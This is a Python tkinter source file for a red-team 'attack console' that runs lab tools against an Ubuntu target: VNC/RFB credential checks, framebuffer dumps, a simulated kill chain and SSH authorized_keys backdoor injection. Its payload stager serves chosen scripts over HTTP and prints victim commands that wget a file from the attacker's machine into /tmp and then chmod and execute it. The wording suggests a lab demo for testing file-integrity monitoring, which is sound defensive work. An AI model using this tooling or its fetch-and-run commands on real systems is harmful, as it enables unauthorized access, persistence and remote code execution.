#!/usr/bin/env python3
"""
vnc_gui.py — VEIL Red Team Attack Console (GUI launcher).

A dark-themed desktop console to select and run the demo tools against the
Ubuntu target, plus a payload stager that serves local files over HTTP.

Pure Python stdlib (tkinter, http.server, threading), no third-party packages.

Run:   python3 vnc_gui.py
"""
import functools
import http.server
import os
import queue
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import tkinter as tk
from tkinter import filedialog, messagebox

if getattr(sys, "frozen", False):
    # Running as a PyInstaller one-file bundle: helper scripts live next to the executable.
    PROJECT_DIR = os.path.dirname(os.path.abspath(sys.argv[0]))
else:
    PROJECT_DIR = os.path.dirname(os.path.abspath(__file__))

# ---------------------------------------------------------------------------
# Palette (dark, terminal-ish)
# ---------------------------------------------------------------------------
BG         = "#0f111a"
PANEL      = "#161a24"
FIELD_BG   = "#0b0e15"
ACCENT     = "#00d4aa"
ACCENT_HI  = "#00e8bb"
STAGE      = "#4dabf7"   # payload staging button
STAGE_HI   = "#6ec1ff"
DANGER     = "#ff5c7a"
DANGER_HI  = "#ff7c99"
RED_HEX    = "#ff5555"   # VEIL logo red
TEXT       = "#e8eaf0"
MUTED      = "#8b91a0"
OUT_BG     = "#0a0c12"
OUT_CMD    = "#7fb7ff"   # command echo
OUT_BODY   = "#b7f7c0"   # normal output
OUT_GOOD   = "#37f5a0"   # success highlights
OUT_BAD    = "#ff7c9c"   # errors

# ---------------------------------------------------------------------------
# Action definitions: key -> (title, description)
# ---------------------------------------------------------------------------
ACTIONS = [
    ("full",   "Full VNC verification (demo.sh)",
               "One-shot scan: nmap + RFB banner + same-password auth on both ports."),
    ("chain",  "Attack kill chain (attack_chain.py)",
               "Simulated recon -> payload drop -> verify -> engage, all 4 phases."),
    ("inject", "SSH backdoor injection (inject_persistence.py)",
               "Append a dummy key to authorized_keys to trigger the FIM (Check D)."),
    ("probe",  "RFB banner probe (rfb_probe.py)",
               "Confirm both 5901 and 45001 speak the RFB protocol."),
    ("auth",   "RFB credential check (rfb_auth.py)",
               "Prove both servers accept the same VNC password."),
    ("fb",     "Framebuffer content (rfb_framebuffer.py)",
               "Dump pixels to show black screen vs a real desktop."),
]

SUBTITLE_FONT = ("Helvetica", 9)
BODY_FONT = ("Helvetica", 10)
SMALL_FONT = ("Helvetica", 9)
MONO_FONT = ("Courier", 10)

# Strip ANSI SGR escape codes from captured subprocess output.
ANSI_RE = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")

# VEIL logo (FIGlet "big" font) — shown in the header and matched by attack_chain.py.
VEIL_BANNER = r"""__      ________ _____ _
\ \    / /  ____|_   _| |
 \ \  / /| |__    | | | |
  \ \/ / |  __|   | | | |
   \  /  | |____ _| |_| |____
    \/   |______|_____|______|"""

# ---------------------------------------------------------------------------
# Payload stager
# ---------------------------------------------------------------------------
PAYLOADS_DIR = os.path.join(PROJECT_DIR, "payloads")
SUPPORTED_EXTS = {".txt", ".rtf", ".doc", ".docx", ".fountain",
                  ".py", ".sh", ".ps1", ".bat", ".js"}
FILETYPES = [
    ("All Supported Files", "*.txt *.rtf *.doc *.docx *.fountain *.py *.sh *.ps1 *.bat *.js"),
    ("Plain Text", "*.txt"),
    ("Rich Text Format", "*.rtf"),
    ("Microsoft Word", "*.doc *.docx"),
    ("Fountain", "*.fountain"),
    ("Scripts", "*.py *.sh *.ps1 *.bat *.js"),
]


def get_lan_ip():
    """Return the Kali IP reachable from the victim (default-route source IP)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))  # no packet sent; just picks the route source IP
        ip = s.getsockname()[0]
        if ip and not ip.startswith("127."):
            return ip
    except Exception:
        pass
    finally:
        s.close()
    try:
        ip = socket.gethostbyname(socket.gethostname())
        if ip and not ip.startswith("127."):
            return ip
    except Exception:
        pass
    return "127.0.0.1"


class VncGui:
    def __init__(self, root):
        self.root = root
        self.root.title("VEIL — Red Team Attack Console")
        self.root.configure(bg=BG)
        self.root.geometry("860x640")
        self.root.minsize(720, 560)

        self.q = queue.Queue()
        self.current_proc = None
        self.running = False
        self.temp_files = []
        self.httpd = None
        self.http_thread = None

        # state variables
        self.ip_var = tk.StringVar(value="")
        self.vnc_pass_var = tk.StringVar(value="labpass1")
        self.ssh_user_var = tk.StringVar(value="ubuntu")
        self.ssh_pass_var = tk.StringVar(value="")
        self.action_var = tk.StringVar(value=ACTIONS[0][0])

        self._build_ui()
        self._bind_actions()

    # ------------------------------------------------------------------ UI --
    def _build_ui(self):
        self.root.grid_rowconfigure(4, weight=1)
        self.root.grid_columnconfigure(0, weight=1)

        # header
        header = tk.Frame(self.root, bg=BG)
        header.grid(row=0, column=0, sticky="ew", padx=20, pady=(18, 10))
        tk.Label(header, text=VEIL_BANNER, font=MONO_FONT, fg=RED_HEX, bg=BG,
                 justify="left").pack(anchor="w")
        tk.Label(header, text="RED TEAM ATTACK CONSOLE — select an action, set the target, run.",
                 font=SUBTITLE_FONT, fg=MUTED, bg=BG).pack(anchor="w", pady=(6, 0))
        # accent underline
        tk.Frame(header, bg=RED_HEX, height=2).pack(anchor="w", fill="x", pady=(8, 0))

        # config panel
        config = tk.Frame(self.root, bg=PANEL, padx=14, pady=12)
        config.grid(row=1, column=0, sticky="ew", padx=20, pady=(4, 10))
        config.grid_columnconfigure(1, weight=1)
        config.grid_columnconfigure(3, weight=1)
        self._field(config, 0, 0, "Target IP", self.ip_var)
        self._field(config, 0, 2, "VNC password", self.vnc_pass_var, show="•")
        self._field(config, 1, 0, "SSH user", self.ssh_user_var)
        self._field(config, 1, 2, "SSH password", self.ssh_pass_var, show="•")

        # actions panel
        actions = tk.Frame(self.root, bg=PANEL, padx=14, pady=12)
        actions.grid(row=2, column=0, sticky="ew", padx=20, pady=(0, 10))
        tk.Label(actions, text="SELECT ACTION", font=SMALL_FONT, fg=ACCENT, bg=PANEL).grid(
            row=0, column=0, sticky="w")
        self.listbox = tk.Listbox(
            actions, height=len(ACTIONS), bg=FIELD_BG, fg=TEXT,
            selectbackground=ACCENT, selectforeground="#04140f",
            highlightthickness=0, borderwidth=0, font=BODY_FONT,
            activestyle="none", exportselection=False,
        )
        self.listbox.grid(row=1, column=0, sticky="ew", pady=(8, 0))
        for key, title, _ in ACTIONS:
            self.listbox.insert("end", f"  {title}")
        self.listbox.selection_set(0)
        actions.grid_columnconfigure(0, weight=1)

        self.desc_label = tk.Label(actions, text=ACTIONS[0][2], font=SMALL_FONT,
                                   fg=MUTED, bg=PANEL, wraplength=760, justify="left")
        self.desc_label.grid(row=2, column=0, sticky="w", pady=(8, 0))

        # buttons
        buttons = tk.Frame(self.root, bg=BG)
        buttons.grid(row=3, column=0, sticky="ew", padx=20, pady=(0, 10))
        self.run_btn = tk.Button(buttons, text="▶  RUN", font=("Helvetica", 11, "bold"),
                                 bg=ACCENT, fg="#04140f", activebackground=ACCENT_HI,
                                 activeforeground="#04140f", relief="flat", padx=26, pady=6,
                                 cursor="hand2", command=self.start_run)
        self.run_btn.pack(side="left")
        self.stage_btn = tk.Button(buttons, text="▲  STAGE PAYLOAD", font=("Helvetica", 11, "bold"),
                                   bg=STAGE, fg="#04101f", activebackground=STAGE_HI,
                                   activeforeground="#04101f", relief="flat", padx=20, pady=6,
                                   cursor="hand2", command=self._stage_payload)
        self.stage_btn.pack(side="left", padx=(10, 0))
        self.stop_btn = tk.Button(buttons, text="■  STOP", font=("Helvetica", 11, "bold"),
                                  bg=DANGER, fg="#2a060f", activebackground=DANGER_HI,
                                  activeforeground="#2a060f", relief="flat", padx=26, pady=6,
                                  cursor="hand2", command=self.stop_run, state="disabled")
        self.stop_btn.pack(side="left", padx=(10, 0))
        self.status_dot = tk.Label(buttons, text="●", font=("Helvetica", 12),
                                   fg=MUTED, bg=BG)
        self.status_dot.pack(side="left", padx=(16, 6))
        self.status_label = tk.Label(buttons, text="Ready", font=SMALL_FONT, fg=MUTED, bg=BG)
        self.status_label.pack(side="left")

        # output
        out_frame = tk.Frame(self.root, bg=BG)
        out_frame.grid(row=4, column=0, sticky="nsew", padx=20, pady=(0, 8))
        out_frame.grid_rowconfigure(1, weight=1)
        out_frame.grid_columnconfigure(0, weight=1)
        tk.Label(out_frame, text="OUTPUT", font=SMALL_FONT, fg=ACCENT, bg=BG).grid(
            row=0, column=0, sticky="w")
        self.out = tk.Text(out_frame, bg=OUT_BG, fg=OUT_BODY, insertbackground=TEXT,
                           font=MONO_FONT, relief="flat", borderwidth=0, padx=10, pady=8,
                           wrap="word", state="disabled")
        scroll = tk.Scrollbar(out_frame, command=self.out.yview, bg=PANEL,
                              troughcolor=FIELD_BG, activebackground=ACCENT, borderwidth=0)
        self.out.configure(yscrollcommand=scroll.set)
        self.out.grid(row=1, column=0, sticky="nsew")
        scroll.grid(row=1, column=1, sticky="ns")

        # text tags
        self.out.tag_configure("cmd", foreground=OUT_CMD)
        self.out.tag_configure("body", foreground=OUT_BODY)
        self.out.tag_configure("good", foreground=OUT_GOOD)
        self.out.tag_configure("bad", foreground=OUT_BAD)
        self.out.tag_configure("info", foreground=MUTED)

        self._append("Select an action and press RUN, or stage a payload.\n", "info")

    def _field(self, parent, row, col, label, var, show=None):
        tk.Label(parent, text=label.upper(), font=SMALL_FONT, fg=MUTED, bg=PANEL).grid(
            row=row, column=col, sticky="w", padx=(0, 8), pady=4)
        e = tk.Entry(parent, textvariable=var, bg=FIELD_BG, fg=TEXT,
                     insertbackground=TEXT, relief="flat", font=BODY_FONT,
                     highlightthickness=1, highlightbackground="#2a3040",
                     highlightcolor=ACCENT, show=show or "")
        e.grid(row=row, column=col + 1, sticky="ew", pady=4)
        return e

    def _bind_actions(self):
        self.listbox.bind("<<ListboxSelect>>", self._on_select)
        self.root.bind("<Return>", lambda e: self.start_run())

    def _on_select(self, _evt):
        idx = self.listbox.curselection()
        if not idx:
            return
        key = ACTIONS[idx[0]][0]
        self.action_var.set(key)
        self.desc_label.configure(text=ACTIONS[idx[0]][2])

    # -------------------------------------------------------------- output --
    def _append(self, text, tag="body"):
        text = ANSI_RE.sub("", text)
        self.out.configure(state="normal")
        self.out.insert("end", text, tag)
        self.out.configure(state="disabled")
        self.out.see("end")

    def _clear_output(self):
        self.out.configure(state="normal")
        self.out.delete("1.0", "end")
        self.out.configure(state="disabled")

    def _set_status(self, text, color=MUTED):
        self.status_label.configure(text=text, fg=color)
        self.status_dot.configure(fg=color)
        self._refresh_buttons()

    def _refresh_buttons(self):
        self.run_btn.configure(state="disabled" if self.running else "normal")
        self.stage_btn.configure(state="disabled" if self.running else "normal")
        self.stop_btn.configure(
            state="normal" if (self.running or self.httpd is not None) else "disabled"
        )

    # ------------------------------------------------------- payload stager --
    def _stage_payload(self):
        path = filedialog.askopenfilename(
            title="Stage a payload",
            initialdir=os.path.expanduser("~"),
            filetypes=FILETYPES,
        )
        if not path:
            return  # cancelled
        ext = os.path.splitext(path)[1].lower()
        if ext not in SUPPORTED_EXTS:
            messagebox.showwarning(
                "Unsupported file type",
                f"Unsupported extension '{ext or '(none)'}'.\n\n"
                f"Supported: {', '.join(sorted(SUPPORTED_EXTS))}",
            )
            return

        filename = os.path.basename(path)
        os.makedirs(PAYLOADS_DIR, exist_ok=True)
        shutil.copy2(path, os.path.join(PAYLOADS_DIR, filename))

        self._append(f"[PAYLOAD STAGED] File: {filename}\n", "good")
        if self.httpd is None:
            if not self._start_http_server(PAYLOADS_DIR):
                return
            self._append("HTTP Server started on port 8000\n\n", "info")
        else:
            self._append("HTTP Server already running on port 8000\n\n", "info")

        kali_ip = get_lan_ip()
        self._append("[VICTIM COMMANDS]\n", "info")
        self._append(f"wget http://{kali_ip}:8000/{filename} -O /tmp/{filename}\n", "cmd")
        self._append(f"chmod +x /tmp/{filename} && /tmp/{filename}\n", "cmd")
        self._set_status("Serving on 8000", ACCENT)

    def _start_http_server(self, directory):
        handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=directory)
        try:
            self.httpd = http.server.ThreadingHTTPServer(("0.0.0.0", 8000), handler)
        except OSError as e:
            messagebox.showerror("HTTP server", f"Could not start server on port 8000: {e}")
            return False
        self.http_thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.http_thread.start()
        return True

    def _stop_http_server(self):
        if self.httpd is None:
            return
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:
            pass
        self.httpd = None
        self.http_thread = None

    # -------------------------------------------------------------- runner --
    def selected_action_key(self):
        sel = self.listbox.curselection()
        return ACTIONS[sel[0]][0] if sel else None

    def build_jobs(self, action):
        ip = self.ip_var.get().strip()
        env = dict(os.environ)
        jobs = []  # (argv, env)

        def py(name):
            return ["python3", os.path.join(PROJECT_DIR, name)]

        if action == "full":
            env["VNC_PASSWORD"] = self.vnc_pass_var.get()
            jobs.append((["bash", os.path.join(PROJECT_DIR, "demo.sh"), ip], env))
        elif action == "chain":
            jobs.append((py("attack_chain.py") + [ip, self.vnc_pass_var.get()], env))
        elif action == "inject":
            env["SSHPASS"] = self.ssh_pass_var.get()
            jobs.append((py("inject_persistence.py") + [ip, self.ssh_user_var.get()], env))
        elif action in ("probe", "auth", "fb"):
            pwfile = self._make_pwfile(self.vnc_pass_var.get())
            script = {"probe": "rfb_probe.py", "auth": "rfb_auth.py",
                      "fb": "rfb_framebuffer.py"}[action]
            for port in ("5901", "45001"):
                argv = py(script) + [ip, port]
                if action in ("auth", "fb"):
                    argv.append(pwfile)
                jobs.append((argv, env))
        return jobs

    def _make_pwfile(self, password):
        fd, path = tempfile.mkstemp(prefix="vncgui_pw_")
        os.write(fd, password.encode())
        os.close(fd)
        os.chmod(path, 0o600)
        self.temp_files.append(path)
        return path

    def start_run(self):
        action = self.selected_action_key()
        if not action:
            return
        ip = self.ip_var.get().strip()
        if not ip:
            messagebox.showwarning("Missing target", "Enter the Ubuntu target IP first.")
            return
        if action == "inject" and not self.ssh_pass_var.get():
            if not messagebox.askyesno("No SSH password",
                                       "SSH password is empty; injection may fail. Continue?"):
                return

        jobs = self.build_jobs(action)
        self._clear_output()
        self._append(f"Target: {ip}\n", "info")
        self.running = True
        self._set_status("Running…", ACCENT)
        threading.Thread(target=self._worker, args=(jobs,), daemon=True).start()
        self._poll()

    def _worker(self, jobs):
        for argv, env in jobs:
            self.q.put(("info", f"\n$ {' '.join(argv)}\n"))
            try:
                proc = subprocess.Popen(
                    argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                    text=True, env=env, bufsize=1,
                )
                self.current_proc = proc
                for line in proc.stdout:
                    self.q.put(("out", line))
                proc.wait()
                self.q.put(("info", f"[exit {proc.returncode}]\n"))
            except Exception as e:
                self.q.put(("bad", f"[ERROR] failed to launch: {e}\n"))
        self.q.put(("done", None))

    def _poll(self):
        try:
            while True:
                kind, data = self.q.get_nowait()
                if kind == "done":
                    self._finish_run()
                    return
                if kind == "out":
                    self._colorized(data)
                else:
                    self._append(data, kind)
        except queue.Empty:
            pass
        if self.running:
            self.root.after(50, self._poll)

    def _colorized(self, line):
        low = line.upper()
        if "ERROR" in low or "FAILED" in low or "FAIL" in low or "REFUSED" in low:
            self._append(line, "bad")
        elif any(s in low for s in ("CONFIRMED", "AUTH SUCCESS", "AUTHENTICATION SUCCESSFUL",
                                    "NOT BLACK", "VERDICT")):
            self._append(line, "good")
        else:
            self._append(line, "body")

    def _cleanup_temp(self):
        for path in self.temp_files:
            try:
                os.remove(path)
            except OSError:
                pass
        self.temp_files = []

    def _finish_run(self):
        self.running = False
        self.current_proc = None
        self._set_status("Done", ACCENT)
        self._append("\n[complete]\n", "info")
        self._cleanup_temp()

    def stop_run(self):
        if self.current_proc and self.current_proc.poll() is None:
            self.current_proc.terminate()
            self._append("\n[stopped]\n", "bad")
        self.running = False
        self._stop_http_server()
        self._set_status("Stopped", DANGER)
        self._cleanup_temp()


def main():
    root = tk.Tk()
    VncGui(root)
    if os.environ.get("VNC_GUI_SMOKE"):
        root.after(1500, root.destroy)
    root.mainloop()


if __name__ == "__main__":
    main()
